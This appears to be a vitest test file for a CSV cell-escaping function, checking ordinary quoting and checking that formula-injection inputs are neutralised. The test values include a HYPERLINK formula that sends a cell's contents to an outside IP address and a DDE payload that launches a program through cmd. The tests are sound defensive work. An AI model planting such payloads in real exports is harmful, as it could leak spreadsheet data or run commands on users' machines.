import { describe, expect, it } from 'vitest';
import { csvCell } from '../../src/db/event-export.js';

describe('csvCell', () => {
  it.each([
    ['plain text', 'plain text'],
    ['a,b', '"a,b"'],
    ['say "hi"', '"say ""hi"""'],
    ['two\nlines', '"two\nlines"'],
    [undefined, ''],
    [443, '443'],
  ])('writes %j as %j', (value, cell) => {
    expect(csvCell(value)).toBe(cell);
  });

  it.each([
    '=HYPERLINK("http://203.0.113.9/?"&A1,"x")',
    "+cmd|' /C calc'!A0",
    '-2+3',
    '@SUM(A1)',
    '\t=1+1',
    '\r=1+1',
    '\n=1+1',
  ])('gives a spreadsheet no formula to run: %j', (value) => {
    expect(csvCell(value)).toMatch(/^"?'/);
  });
});
